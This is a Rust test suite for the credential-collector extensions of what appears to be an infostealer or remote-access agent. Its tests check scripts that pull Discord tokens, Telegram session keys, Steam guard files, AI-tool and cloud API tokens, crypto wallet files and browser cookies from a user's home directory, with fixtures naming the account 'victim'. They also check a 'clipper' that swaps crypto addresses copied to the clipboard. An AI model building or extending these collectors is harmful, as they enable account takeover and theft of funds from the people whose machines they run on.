// tests/extension_collectors.rs
//
// Behavioural tests for the session-token collector extension set:
// extensions/cred_discord.rhai, cred_telegram.rhai, cred_steam.rhai,
// cred_aitools.rhai, cred_cloudtokens.rhai, cred_wallets.rhai,
// cred_browsers_extra.rhai, cred_sweep.rhai, clipper.rhai,
// clipper_audit.rhai
//
// The scripts run against the real ExtensionManager (full native surface)
// with fixture trees under a TempDir. Every collector takes an optional
// home-directory override as args[0], so no process env is touched and
// the tests stay parallel-safe. Platform branches that cannot run on the
// CI host (Windows registry, macOS layout) are exercised for skip
// behaviour only.
//
// Coverage per script: JSON output shape, token/format validation rules,
// and graceful absence handling (present:false, never an error).

use rcm::agent::scripting::ExtensionManager;
use serde_json::Value;
use std::fs;
use tempfile::TempDir;

const CRED_DISCORD: &str = include_str!("../extensions/cred_discord.rhai");
const CRED_TELEGRAM: &str = include_str!("../extensions/cred_telegram.rhai");
const CRED_STEAM: &str = include_str!("../extensions/cred_steam.rhai");
const CRED_AITOOLS: &str = include_str!("../extensions/cred_aitools.rhai");
const CRED_CLOUD: &str = include_str!("../extensions/cred_cloudtokens.rhai");
const CRED_WALLETS: &str = include_str!("../extensions/cred_wallets.rhai");
const CRED_BROWSERS: &str = include_str!("../extensions/cred_browsers_extra.rhai");
const CRED_SWEEP: &str = include_str!("../extensions/cred_sweep.rhai");
const CLIPPER: &str = include_str!("../extensions/clipper.rhai");
const CLIPPER_AUDIT: &str = include_str!("../extensions/clipper_audit.rhai");

fn run(script: &str, args: Vec<String>) -> String {
    ExtensionManager::new().run_script(script, args)
}

fn home(dir: &TempDir) -> String {
    dir.path().to_string_lossy().to_string()
}

fn run_json(script: &str, dir: &TempDir) -> Value {
    let out = run(script, vec![home(dir)]);
    serde_json::from_str(&out)
        .unwrap_or_else(|e| panic!("script output is not valid JSON: {}\noutput: {}", e, &out[..out.len().min(400)]))
}

fn mkfile(dir: &TempDir, rel: &str, content: &[u8]) {
    let p = dir.path().join(rel);
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, content).unwrap();
}

// A format-valid standard Discord token (59 chars) and an MFA token (89).
fn std_token() -> String {
    format!("M{}.{}.{}", "A".repeat(23), "B".repeat(6), "C".repeat(27))
}

fn mfa_token() -> String {
    format!("mfa.{}", "D".repeat(84))
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_discord.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn discord_empty_home_reports_all_absent() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_DISCORD, &dir);
    assert_eq!(v["source"], "discord");
    assert_eq!(v["clients_present"], 0);
    assert_eq!(v["token_count"], 0);
    let clients = v["clients"].as_array().unwrap();
    assert_eq!(clients.len(), 4, "four known clients are always reported");
    for c in clients {
        assert_eq!(c["present"], false);
    }
    assert_eq!(v["mods"]["betterdiscord"]["present"], false);
    assert!(v["forks"].as_array().unwrap().is_empty());
}

#[test]
fn discord_extracts_valid_tokens_and_drops_invalid() {
    let dir = TempDir::new().unwrap();
    let good = std_token();
    let mfa = mfa_token();
    let content = format!(
        "garbage {{\"token\":\"{}\"}} more {} and invalids Mshort.to.oken mfa.tooshort X{}",
        good, mfa, "E".repeat(58)
    );
    mkfile(&dir, ".config/discord/Local Storage/leveldb/0001.ldb", content.as_bytes());
    let v = run_json(CRED_DISCORD, &dir);
    assert_eq!(v["clients_present"], 1);
    assert_eq!(v["token_count"], 2, "exactly the two format-valid tokens");
    let tokens: Vec<&str> = v["clients"][0]["tokens"]
        .as_array().unwrap().iter().map(|t| t.as_str().unwrap()).collect();
    assert!(tokens.contains(&good.as_str()));
    assert!(tokens.contains(&mfa.as_str()));
    assert_eq!(v["clients"][0]["store"]["present"], true);
    assert!(v["clients"][0]["store"]["files"].as_i64().unwrap() >= 1);
}

#[test]
fn discord_discovers_forks_and_skips_oversized_files() {
    let dir = TempDir::new().unwrap();
    // Fork client: name contains "discord" but is not a main client.
    mkfile(&dir, ".config/discordmodded/Local Storage/leveldb/0001.log",
           std_token().as_bytes());
    // Oversized file in a main client must be skipped, not scanned.
    let big = vec![b'x'; 300 * 1024];
    mkfile(&dir, ".config/discord/Local Storage/leveldb/big.ldb", &big);
    let v = run_json(CRED_DISCORD, &dir);
    let forks = v["forks"].as_array().unwrap();
    assert_eq!(forks.len(), 1);
    assert_eq!(forks[0]["name"], "discordmodded");
    assert_eq!(forks[0]["tokens"][0], Value::String(std_token()));
    // The main client is present but its oversized file yields nothing.
    assert_eq!(v["clients"][0]["present"], true);
    assert_eq!(v["clients"][0]["tokens"].as_array().unwrap().len(), 0);
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_telegram.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn telegram_absent_is_clean_skip() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_TELEGRAM, &dir);
    assert_eq!(v["source"], "telegram");
    assert_eq!(v["installs_present"], 0);
    for inst in v["installs"].as_array().unwrap() {
        assert_eq!(inst["present"], false);
    }
}

#[test]
fn telegram_captures_key_files_and_lists_tree() {
    let dir = TempDir::new().unwrap();
    mkfile(&dir, ".local/share/TelegramDesktop/tdata/key_datas", b"\xde\xad\xbe\xef");
    mkfile(&dir, ".local/share/TelegramDesktop/tdata/D877F783D5D3EF8C/D877F783D5D3EF8Cs", b"mapdata");
    mkfile(&dir, ".local/share/TelegramDesktop/tdata/user_data/cache0.bin", b"cache");
    let v = run_json(CRED_TELEGRAM, &dir);
    assert_eq!(v["installs_present"], 1);
    let inst = v["installs"].as_array().unwrap().iter()
        .find(|i| i["present"] == true).unwrap().clone();
    let captured = inst["captured"].as_array().unwrap();
    assert!(captured.iter().any(|c| c["path"].as_str().unwrap().ends_with("key_datas")
        && c["data"] == "deadbeef"), "key_datas captured as hex: {}", inst);
    assert!(inst["files"].as_i64().unwrap() >= 3);
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_steam.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn steam_absent_is_clean_skip() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_STEAM, &dir);
    assert_eq!(v["source"], "steam");
    assert_eq!(v["installs_present"], 0);
    assert_eq!(v["ssfn_total"], 0);
}

#[test]
fn steam_captures_vdf_text_and_ssfn_hex() {
    let dir = TempDir::new().unwrap();
    mkfile(&dir, ".local/share/Steam/config/loginusers.vdf",
           b"\"users\"\n{\n\t\"76561198000000000\"\n\t{\n\t\t\"AccountName\"\t\t\"victim\"\n\t}\n}\n");
    mkfile(&dir, ".local/share/Steam/config/config.vdf", b"\"InstallConfigStore\"\n{\n}\n");
    mkfile(&dir, ".local/share/Steam/ssfn123456789", b"\x01\x02guard");
    mkfile(&dir, ".local/share/Steam/steam.dll", b"noise"); // not ssfn*, ignored
    let v = run_json(CRED_STEAM, &dir);
    assert_eq!(v["installs_present"], 1);
    assert_eq!(v["ssfn_total"], 1);
    let inst = v["installs"].as_array().unwrap().iter()
        .find(|i| i["present"] == true).unwrap().clone();
    let login = inst["loginusers_vdf"]["content"].as_str().unwrap();
    assert!(login.contains("victim"), "loginusers.vdf captured as text");
    assert_eq!(inst["ssfn"][0]["captured"], true);
    assert_eq!(inst["ssfn"][0]["data"], "01026775617264", "ssfn captured as hex");
    assert_eq!(inst["config_vdf"]["present"], true);
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_aitools.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn aitools_empty_home_reports_all_absent() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_AITOOLS, &dir);
    assert_eq!(v["source"], "ai_tools");
    assert_eq!(v["tools_present"], 0);
    let tools = v["tools"].as_array().unwrap();
    assert_eq!(tools.len(), 11, "cursor x2, windsurf x2, copilot, gemini, kiro, codex, claude, chatgpt, jetbrains");
    for t in tools {
        assert_eq!(t["present"], false, "{} should be absent", t["tool"]);
    }
}

#[test]
fn aitools_captures_auth_files_and_scans_secrets() {
    let dir = TempDir::new().unwrap();
    mkfile(&dir, ".config/Cursor/User/globalStorage/storage.json", b"{\"theme\":\"dark\"}");
    mkfile(&dir, ".config/Cursor/User/globalStorage/state.vscdb", b"SQLite format 3\0blob");
    mkfile(&dir, ".codex/auth.json", b"{\"OPENAI_API_KEY\":\"sk-abcdefghijklmnopqrstuvwxyz123456\"}");
    mkfile(&dir, ".claude/credentials.json", b"{\"claudeAiOauth\":{\"accessToken\":\"tok\"}}");
    mkfile(&dir, ".gemini/.env", b"GEMINI_API_KEY=AIza01234567890123456789012345678901234\n");
    let v = run_json(CRED_AITOOLS, &dir);
    assert!(v["tools_present"].as_i64().unwrap() >= 4, "cursor, codex, claude, gemini");
    let tools = v["tools"].as_array().unwrap();
    let cursor = tools.iter().find(|t| t["tool"] == "cursor").unwrap();
    assert_eq!(cursor["present"], true);
    assert_eq!(cursor["state_vscdb"]["present"], true);
    assert_eq!(cursor["state_vscdb"]["readable"], false, "sqlite store is metadata-only");
    assert!(cursor["storage_json"]["content"].as_str().unwrap().contains("dark"));
    let codex = tools.iter().find(|t| t["tool"] == "codex").unwrap();
    assert!(codex["auth_json"]["content"].as_str().unwrap().contains("sk-"));
    let claude = tools.iter().find(|t| t["tool"] == "claude_code").unwrap();
    assert_eq!(claude["present"], true);
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_cloudtokens.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn cloud_empty_home_reports_all_absent() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_CLOUD, &dir);
    assert_eq!(v["source"], "cloud_tokens");
    assert_eq!(v["providers_present"], 0);
    assert_eq!(v["aws"]["present"], false);
    assert_eq!(v["gcp"]["present"], false);
    assert_eq!(v["azure"]["present"], false);
}

#[test]
fn cloud_captures_sso_cache_adc_and_msal_with_signals() {
    let dir = TempDir::new().unwrap();
    mkfile(&dir, ".aws/credentials",
           b"[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\naws_secret_access_key = secret\n");
    mkfile(&dir, ".aws/sso/cache/abc123.json",
           b"{\"accessToken\":\"sso-token-value\",\"expiresAt\":\"2027-01-01\"}");
    mkfile(&dir, ".config/gcloud/application_default_credentials.json",
           b"{\"type\":\"authorized_user\",\"refresh_token\":\"1//0gabc\"}");
    mkfile(&dir, ".azure/msal_token_cache.json",
           b"{\"AccessToken\":{\"e\":{\"secret\":\"eyJhbGciOiJIUzI1NiIs.eyJhdWQiOiJ4eHh4eHh4eHh4.QWxhZGRpbg\"}}}");
    let v = run_json(CRED_CLOUD, &dir);
    assert_eq!(v["providers_present"], 3);
    let aws = &v["aws"];
    assert_eq!(aws["present"], true);
    let creds = aws["credentials"]["signals"].as_array().unwrap();
    assert!(creds.iter().any(|s| s == "aws_key_id"), "AKIA key id signalled");
    assert_eq!(aws["sso_cache_present"], true);
    let sso_file = &aws["sso_cache"].as_array().unwrap()[0];
    assert!(sso_file["signals"].as_array().unwrap().iter().any(|s| s == "aws_sso_token"));
    assert!(sso_file["content"].as_str().unwrap().contains("sso-token-value"));
    let gcp = &v["gcp"];
    assert_eq!(gcp["present"], true);
    assert!(gcp["adc"]["signals"].as_array().unwrap().iter().any(|s| s == "gcp_refresh_token"));
    let az = &v["azure"];
    assert_eq!(az["present"], true);
    assert!(az["msal_token_cache"]["signals"].as_array().unwrap().iter().any(|s| s == "jwt"));
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_wallets.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn wallets_empty_home_reports_all_absent() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_WALLETS, &dir);
    assert_eq!(v["source"], "wallets");
    assert_eq!(v["wallets_present"], 0);
    assert_eq!(v["captured_files_total"], 0);
    assert!(v["extension_vaults"].as_array().unwrap().is_empty());
    let wallets = v["desktop_wallets"].as_array().unwrap();
    assert!(!wallets.is_empty(), "the wallet list is always reported");
    for w in wallets {
        assert_eq!(w["present"], false);
    }
}

#[test]
fn wallets_captures_key_files_and_tags_known_extension_vaults() {
    let dir = TempDir::new().unwrap();
    mkfile(&dir, ".electrum/wallets/default_wallet", b"{\"seed_version\":17,\"keystore\":\"x\"}");
    mkfile(&dir, ".electrum/wallets/history.txt", b"not a key file name");
    mkfile(&dir, ".config/BraveSoftware/Brave-Browser/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn/000003.log",
           b"vault blob");
    mkfile(&dir, ".config/BraveSoftware/Brave-Browser/Default/Local Extension Settings/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa/000003.log",
           b"other ext");
    let v = run_json(CRED_WALLETS, &dir);
    assert_eq!(v["wallets_present"], 1);
    let electrum = v["desktop_wallets"].as_array().unwrap().iter()
        .find(|w| w["wallet"] == "electrum").unwrap();
    assert_eq!(electrum["present"], true);
    let captured = electrum["captured"].as_array().unwrap();
    assert_eq!(captured.len(), 1, "only the key-file-named file is captured");
    assert!(captured[0]["path"].as_str().unwrap().ends_with("default_wallet"));
    assert_eq!(captured[0]["data"], hex::encode("{\"seed_version\":17,\"keystore\":\"x\"}"));
    let vaults = v["extension_vaults"].as_array().unwrap();
    assert_eq!(vaults.len(), 1);
    assert_eq!(vaults[0]["browser"], "brave");
    assert_eq!(vaults[0]["known_wallets"], 1);
    let exts = vaults[0]["extensions"].as_array().unwrap();
    assert_eq!(exts.len(), 2, "every extension ID is listed");
    let mm = exts.iter().find(|e| e["id"] == "nkbihfbeogaeaoehlefnkodbefgpgknn").unwrap();
    assert_eq!(mm["wallet"], "metamask");
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_browsers_extra.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn browsers_extra_absent_is_clean_skip() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_BROWSERS, &dir);
    assert_eq!(v["source"], "browsers_extra");
    assert_eq!(v["browsers_present"], 0);
    assert_eq!(v["cookies_total"], 0);
    for b in v["browsers"].as_array().unwrap() {
        assert_eq!(b["present"], false);
    }
}

// Skeleton profile: the extension embeds the dep-cred-native natives' raw
// DEP_MISSING string into its JSON document, so the structured-output
// contract only holds with the capability compiled in.
#[cfg(feature = "dep-cred-native")]
#[test]
fn browsers_extra_reads_cookies_and_inventories_stores() {
    let dir = TempDir::new().unwrap();
    // Build a real Chromium-style Cookies sqlite db under a Brave profile.
    let netdir = dir.path().join(".config/BraveSoftware/Brave-Browser/Default/Network");
    fs::create_dir_all(&netdir).unwrap();
    let conn = rusqlite::Connection::open(netdir.join("Cookies")).unwrap();
    conn.execute_batch(
        "CREATE TABLE cookies (host_key TEXT, name TEXT, path TEXT, is_secure INTEGER,
                               expires_utc INTEGER, value TEXT, encrypted_value BLOB);
         INSERT INTO cookies VALUES ('example.com','sid','/',1,2000000000,'plaintext-value','');"
    ).unwrap();
    drop(conn);
    mkfile(&dir, ".config/BraveSoftware/Brave-Browser/Default/Login Data", b"sqlite");
    mkfile(&dir, ".config/BraveSoftware/Brave-Browser/Local State", b"{\"os_crypt\":{}}");
    let v = run_json(CRED_BROWSERS, &dir);
    assert_eq!(v["browsers_present"], 1);
    assert_eq!(v["cookies_total"], 1);
    let brave = v["browsers"].as_array().unwrap().iter()
        .find(|b| b["browser"] == "brave").unwrap();
    assert_eq!(brave["local_state"]["present"], true);
    let prof = &brave["profiles"][0];
    assert_eq!(prof["profile"], "Default");
    assert_eq!(prof["cookies"]["cookies"], 1);
    let row = &prof["cookies"]["rows"][0];
    assert_eq!(row["host"], "example.com");
    assert_eq!(row["value"], "plaintext-value", "clear value emitted; no ciphertext to decrypt");
    assert_eq!(prof["login_data"]["present"], true);
}

// ─────────────────────────────────────────────────────────────────────────────
// cred_sweep.rhai
// ─────────────────────────────────────────────────────────────────────────────

// Skeleton profile: the extension embeds the dep-cred-native natives' raw
// DEP_MISSING string into its JSON document, so the structured-output
// contract only holds with the capability compiled in.
#[cfg(feature = "dep-cred-native")]
#[test]
fn sweep_empty_home_is_clean_and_structured() {
    let dir = TempDir::new().unwrap();
    let v = run_json(CRED_SWEEP, &dir);
    assert_eq!(v["source"], "cred_sweep");
    for key in ["sweep", "files", "discord", "telegram", "steam", "ai_tools",
                "cloud", "wallets", "browsers_extra"] {
        assert!(v.get(key).is_some(), "merged document carries {}", key);
    }
    assert_eq!(v["discord"]["present"], false);
    assert_eq!(v["telegram"]["present"], false);
    assert_eq!(v["steam"]["present"], false);
    assert_eq!(v["ai_tools"]["present"], false);
    assert_eq!(v["wallets"]["count"], 0);
    assert_eq!(v["browsers_extra"]["count"], 0);
}

// Skeleton profile: the extension embeds the dep-cred-native natives' raw
// DEP_MISSING string into its JSON document, so the structured-output
// contract only holds with the capability compiled in.
#[cfg(feature = "dep-cred-native")]
#[test]
fn sweep_merges_collector_results() {
    let dir = TempDir::new().unwrap();
    mkfile(&dir, ".config/discord/Local Storage/leveldb/0001.ldb", std_token().as_bytes());
    mkfile(&dir, ".local/share/TelegramDesktop/tdata/key_datas", b"\x01\x02");
    mkfile(&dir, ".local/share/Steam/config/loginusers.vdf", b"\"users\"\n{\n}\n");
    mkfile(&dir, ".local/share/Steam/ssfn999", b"guard");
    mkfile(&dir, ".aws/sso/cache/kiro-auth-token.json", b"{\"accessToken\":\"k\"}");
    mkfile(&dir, ".codex/auth.json", b"{\"token\":\"t\"}");
    mkfile(&dir, ".electrum/wallets/default_wallet", b"w");
    mkfile(&dir, ".config/vivaldi/Default/placeholder", b"x");
    let v = run_json(CRED_SWEEP, &dir);
    assert_eq!(v["discord"]["token_count"], 1);
    assert_eq!(v["discord"]["tokens"][0], Value::String(std_token()));
    assert_eq!(v["telegram"]["present"], true);
    assert_eq!(v["steam"]["present"], true);
    assert_eq!(v["steam"]["ssfn_files"], 1);
    assert_eq!(v["ai_tools"]["present"], true);
    assert!(v["cloud"]["aws_sso_cache_files"].as_i64().unwrap() >= 1);
    assert!(v["wallets"]["count"].as_i64().unwrap() >= 1);
    assert!(v["browsers_extra"]["count"].as_i64().unwrap() >= 1);
    assert_eq!(v["browsers_extra"]["found"][0]["browser"], "vivaldi");
}

// ─────────────────────────────────────────────────────────────────────────────
// clipper.rhai
// ─────────────────────────────────────────────────────────────────────────────

#[test]
fn clipper_requires_rule_pairs() {
    let dir = TempDir::new().unwrap();
    let _ = dir;
    let out = run(CLIPPER, vec![]);
    assert!(out.starts_with("Usage:"), "no args -> usage: {}", out);
    // odd number of pattern/replacement args -> usage
    let out = run(CLIPPER, vec!["0".into(), "100".into(), "^abc$".into()]);
    assert!(out.starts_with("Usage:"));
}

#[test]
fn clipper_rejects_invalid_regex() {
    let out = run(CLIPPER, vec!["0".into(), "100".into(), "([a-z".into(), "x".into()]);
    assert!(out.contains("invalid regex"), "bad pattern rejected before the loop: {}", out);
}

#[test]
fn clipper_single_pass_graceful_without_clipboard_backend() {
    // duration 0 = one probe; on a headless CI host the clipboard backend
    // is unavailable and the script must still return valid JSON.
    let out = run(CLIPPER, vec![
        "0".into(), "100".into(), "^0x[a-fA-F0-9]{40}$".into(), "0xDEAD".into(),
    ]);
    let v: Value = serde_json::from_str(&out)
        .unwrap_or_else(|e| panic!("clipper output not JSON: {} - {}", e, out));
    assert_eq!(v["source"], "clipper");
    assert!(v["status"] == "ok" || v["status"] == "clipboard_unavailable");
    assert_eq!(v["rules"].as_array().unwrap().len(), 1);
    assert_eq!(v["rules"][0]["replacement"], "0xDEAD");
    assert!(v["iterations"].as_i64().unwrap() >= 1);
    assert!(v["matches"].as_array().unwrap().is_empty(), "no backend, no swaps");
}

// ─────────────────────────────────────────────────────────────────────────────
// clipper_audit.rhai
// ─────────────────────────────────────────────────────────────────────────────

// Skeleton profile: the extension embeds the dep-media natives' raw
// DEP_MISSING string into its JSON document, so the structured-output
// contract only holds with the capability compiled in.
#[cfg(feature = "dep-media")]
#[test]
fn clipper_audit_reports_structure_and_honest_caveat() {
    let out = run(CLIPPER_AUDIT, vec![]);
    let v: Value = serde_json::from_str(&out)
        .unwrap_or_else(|e| panic!("audit output not JSON: {} - {}", e, out));
    assert_eq!(v["source"], "clipper_audit");
    assert!(v["processes_scanned"].as_i64().unwrap() > 0, "our own test process exists");
    assert!(v["findings"].is_array());
    assert!(v["note"].as_str().unwrap().contains("manual review"),
            "findings are labelled as review-required, not verdicts");
    // The test process itself matches no clipper keyword.
    for f in v["findings"].as_array().unwrap() {
        assert!(f.get("kind").is_some() && f.get("evidence").is_some());
    }
}
